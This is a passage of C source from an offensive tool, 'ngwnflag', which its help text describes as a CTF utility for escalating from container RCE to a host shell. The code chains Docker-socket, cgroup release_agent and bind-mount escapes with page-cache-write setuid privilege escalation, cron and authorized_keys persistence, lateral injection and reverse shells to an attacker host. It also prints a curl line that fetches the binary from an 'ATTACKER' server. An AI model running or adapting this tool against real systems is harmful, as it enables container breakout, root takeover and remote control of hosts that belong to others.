            const char *av[] = { pcx, "lpe", "--target", target, NULL };
            execv(pcx, (char *const *)av);
        } else {
            const char *av[] = { pcx, "lpe", NULL };
            execv(pcx, (char *const *)av);
        }
        _exit(127);
    }
    close(pfd[0]);
    char buf[4096];
    snprintf(buf, sizeof(buf), "%s\nexit\n", command);
    (void)write_all_fd(pfd[1], buf, strlen(buf));
    close(pfd[1]);
    int st = 0;
    while (waitpid(p, &st, 0) < 0) {
        if (errno != EINTR) break;
    }
    if (WIFEXITED(st)) return WEXITSTATUS(st);
    return 1;
}

static int cmd_lateral(int argc, char **argv)
{
    const char *pcx = get_pcx_path();
    if (!pcx) return 1;
    const char *av[64];
    int n = 0;
    av[n++] = pcx;
    av[n++] = "inject";
    for (int i = 0; i < argc && n < 62; i++) av[n++] = argv[i];
    av[n] = NULL;
    execv(pcx, (char *const *)av);
    say("[-] exec pcx 失败: %s\n", strerror(errno));
    return 1;
}

static int cmd_probe(int argc, char **argv)
{
    (void)argc; (void)argv;
    const char *pcx = get_pcx_path();
    if (!pcx) return 1;
    const char *av[] = { pcx, "probe", NULL };
    execv(pcx, (char *const *)av);
    say("[-] exec pcx 失败: %s\n", strerror(errno));
    return 1;
}

static int cmd_pcx_passthrough(int argc, char **argv)
{
    const char *pcx = get_pcx_path();
    if (!pcx) return 1;
    const char *av[64];
    int n = 0;
    av[n++] = pcx;
    for (int i = 0; i < argc && n < 62; i++) av[n++] = argv[i];
    av[n] = NULL;
    execv(pcx, (char *const *)av);
    say("[-] exec pcx 失败: %s\n", strerror(errno));
    return 1;
}

/* ------------------------------------------------------------------ */
/* auto chain                                                          */
/* ------------------------------------------------------------------ */

static int try_lpe_reexec(const char *selfpath)
{
    char cmd[PATH_MAX + 512];
    snprintf(cmd, sizeof(cmd),
        "exec %s auto --lhost %s --lport %d --root-stage --result-file %s",
        selfpath, g_lhost, g_lport, g_result_file);
    say("[*] 当前非 root，尝试通过 PCX 页缓存写提权并进入 root stage...\n");
    int rc = cmd_lpe(2, (char *[]){ "lpe", "--command", cmd });
    return rc;
}

static int cmd_auto(int argc, char **argv)
{
    int root_stage = 0;
    const char *lhost = NULL;
    const char *sshkey = NULL;
    const char *result_file = NULL;
    int lport = 4444;
    for (int i = 0; i < argc; i++) {
        if (strcmp(argv[i], "--lhost") == 0 && i + 1 < argc) lhost = argv[++i];
        else if (strcmp(argv[i], "--lport") == 0 && i + 1 < argc) lport = atoi(argv[++i]);
        else if (strcmp(argv[i], "--root-stage") == 0) root_stage = 1;
        else if (strcmp(argv[i], "--ssh-key") == 0 && i + 1 < argc) sshkey = argv[++i];
        else if (strcmp(argv[i], "--result-file") == 0 && i + 1 < argc) result_file = argv[++i];
    }
    if (!lhost || !*lhost) {
        say("[-] auto 需要 --lhost <攻击机IP> [--lport 4444]\n");
        return 1;
    }
    g_lhost = lhost;
    g_lport = lport;
    if (result_file) copy_str(g_result_file, sizeof(g_result_file), result_file);

    say("%s", C_BOLD);
    say("==========================================================\n");
    say("  你管我怎么拿的flag - 从容器 RCE 到宿主机 shell\n");
    say("==========================================================\n");
    say("%s", C_RESET);
    say("[*] lhost=%s lport=%d uid=%u euid=%u%s\n", lhost, lport,
        (unsigned)getuid(), (unsigned)geteuid(), root_stage ? " (root stage)" : "");

    char lp[16];
    snprintf(lp, sizeof(lp), "%d", lport);
    int ok = 0;

    if (geteuid() == 0) {
        say("\n%s[1/4] Docker socket 逃逸%s\n", C_BOLD, C_RESET);
        {
            char *av[] = { "docker-sock", "--lhost", (char *)lhost, "--lport", lp, NULL };
            if (cmd_docker(4, av) == 0) ok = 1;
        }
        if (!ok) {
            say("\n%s[2/4] cgroup v1 release_agent 逃逸%s\n", C_BOLD, C_RESET);
            {
                char *av[] = { "cgroup", "--lhost", (char *)lhost, "--lport", lp, NULL };
                if (cmd_cgroup(4, av) == 0) ok = 1;
            }
        }
        if (!ok) {
            say("\n%s[3/4] 宿主 bind mount 逃逸%s\n", C_BOLD, C_RESET);
            char *av[10];
            int n = 0;
            av[n++] = "host-mount";
            av[n++] = "--lhost";
            av[n++] = (char *)lhost;
            av[n++] = "--lport";
            av[n++] = lp;
            if (sshkey) { av[n++] = "--ssh-key"; av[n++] = (char *)sshkey; }
            av[n] = NULL;
            if (cmd_host_mount(n, av) == 0) ok = 1;
        }
    } else {
        /* Unprivileged first: socket/mount escapes may still be directly usable */
        say("\n%s[1/4] Docker socket 逃逸%s\n", C_BOLD, C_RESET);
        {
            char *av[] = { "docker-sock", "--lhost", (char *)lhost, "--lport", lp, NULL };
            if (cmd_docker(4, av) == 0) ok = 1;
        }
        if (!ok) {
            say("\n%s[2/4] 宿主 bind mount 逃逸%s\n", C_BOLD, C_RESET);
            char *av[10];
            int n = 0;
            av[n++] = "host-mount";
            av[n++] = "--lhost";
            av[n++] = (char *)lhost;
            av[n++] = "--lport";
            av[n++] = lp;
            if (sshkey) { av[n++] = "--ssh-key"; av[n++] = (char *)sshkey; }
            av[n] = NULL;
            if (cmd_host_mount(n, av) == 0) ok = 1;
        }
        if (!ok) {
            say("\n%s[3/4] PCX 提权到 root 后继续%s\n", C_BOLD, C_RESET);
            if (ensure_workdir(0) < 0) {
                say("[-] 无法创建工作目录\n");
            } else {
                char selfpath[PATH_MAX];
                snprintf(selfpath, sizeof(selfpath), "%s/self", g_workdir);
                if (copy_self(selfpath) < 0) {
                    say("[-] 复制自身失败: %s\n", strerror(errno));
                } else {
                    if (!g_result_file[0]) {
                        snprintf(g_result_file, sizeof(g_result_file), "%s/result", g_workdir);
                    }
                    unlink(g_result_file);
                    try_lpe_reexec(selfpath);
                    char res[16] = "";
                    if (read_file(g_result_file, res, sizeof(res)) > 0 && res[0] == '1')
                        ok = 1;
                    unlink(g_result_file);
                }
            }
        }
    }

    if (ok) {
        mark_result(1);
        say("\n%s[+] 逃逸路径已触发，等待宿主机回连到 %s:%d%s\n",
            C_GREEN, lhost, lport, C_RESET);
        say("[*] 攻击机监听: python3 scripts/listen.py -p %d\n", lport);
        say("[*] 清理/还原：pcx restore / pcx lpe --restore / 删除 /etc/cron.d/ngwnflag\n");
        return 0;
    }

    say("\n%s[-] 自动路径未命中。可继续手动尝试：%s\n", C_YELLOW, C_RESET);
    say("    ngwnflag lateral --lhost %s --lport %d   # PCX 共享镜像层横向\n",
        lhost, lport);
    say("    ngwnflag pcx probe\n");
    say("    ngwnflag host-mount --overwrite <挂载文件> --payload-file <脚本> --pad\n");
    say("    ngwnflag docker-sock --tcp 172.17.0.1:2375 --lhost %s --lport %d\n",
        lhost, lport);
    return 2;
}

static void usage(void)
{
    say(
"你管我怎么拿的flag (ngwnflag) -- CTF 靶场容器 RCE -> 宿主机 shell 专用工具\n"
"built on pcx page-cache write primitives (CVE-2026-145930 / CVE-2026-31431 / CVE-2026-43284)\n"
"\n"
"在拿到靶场题目容器 RCE 后上传本静态二进制执行：\n"
"  ngwnflag recon\n"
"      只读侦察：容器/内核/capabilities/namespace/宿主 bind mount/socket/\n"
"      setuid/页缓存写后端\n"
"  ngwnflag auto --lhost IP [--lport 4444]\n"
"      自动链路：docker socket -> host bind mount -> PCX 提权到 root ->\n"
"      cgroup v1 release_agent；每步命中即尝试回连\n"
"  ngwnflag docker-sock --lhost IP [--lport PORT] [--socket PATH|--tcp HOST:PORT]\n"
"      通过挂载的 Docker API 创建特权 + host pid/net 容器并回连\n"
"  ngwnflag cgroup --lhost IP [--lport PORT] [--dry-run]\n"
"      privileged 容器 cgroup v1 release_agent 逃逸\n"
"  ngwnflag host-mount --lhost IP [--lport PORT] [--ssh-key FILE] [--dry-run]\n"
"      分析宿主 bind mount；自动写 host cron / authorized_keys\n"
"  ngwnflag host-mount --overwrite FILE --payload-file FILE [--offset N] [--pad]\n"
"      直接写或通过 PCX 页缓存写覆盖只读宿主挂载文件\n"
"  ngwnflag lpe [--target PATH] [--command CMD]\n"
"      PCX setuid 覆盖提权（可给 root 执行单条命令）\n"
"  ngwnflag lateral --lhost IP [--lport PORT] [pcx inject 参数...]\n"
"      启动 PCX 共享镜像层横向注入控制台\n"
"  ngwnflag probe / pcx <pcx 参数...>\n"
"      透传 PCX 子命令（probe/inject/restore/lpe/k8s/write）\n"
"  ngwnflag revshell --lhost IP --lport PORT [--host-shell]\n"
"      极简静态反弹 shell（内部/脚本使用）\n"
"\n"
"攻击机监听： python3 scripts/listen.py -p 4444\n"
"上传参考：   python3 -m http.server 8000  # 然后 curl http://ATTACKER:8000/ngwnflag -o /tmp/x && chmod +x /tmp/x\n"
    );
}

int main(int argc, char **argv)
{
    init_colors();
    if (argc < 2 || strcmp(argv[1], "help") == 0 ||
        strcmp(argv[1], "--help") == 0 || strcmp(argv[1], "-h") == 0) {
        usage();
        return argc < 2 ? 1 : 0;
    }
    const char *cmd = argv[1];
    if (strcmp(cmd, "recon") == 0) { cmd_recon(argc - 2, argv + 2); return 0; }
    if (strcmp(cmd, "revshell") == 0) return cmd_revshell(argc - 2, argv + 2);
    if (strcmp(cmd, "docker-sock") == 0) return cmd_docker(argc - 2, argv + 2);
    if (strcmp(cmd, "cgroup") == 0) return cmd_cgroup(argc - 2, argv + 2);
    if (strcmp(cmd, "host-mount") == 0) return cmd_host_mount(argc - 2, argv + 2);
    if (strcmp(cmd, "lpe") == 0) return cmd_lpe(argc - 2, argv + 2);
    if (strcmp(cmd, "lateral") == 0) return cmd_lateral(argc - 2, argv + 2);
    if (strcmp(cmd, "probe") == 0) return cmd_probe(argc - 2, argv + 2);
    if (strcmp(cmd, "pcx") == 0) return cmd_pcx_passthrough(argc - 2, argv + 2);
    if (strcmp(cmd, "auto") == 0) return cmd_auto(argc - 2, argv + 2);
    say("[-] 未知子命令: %s\n\n", cmd);
    usage();
    return 1;
}
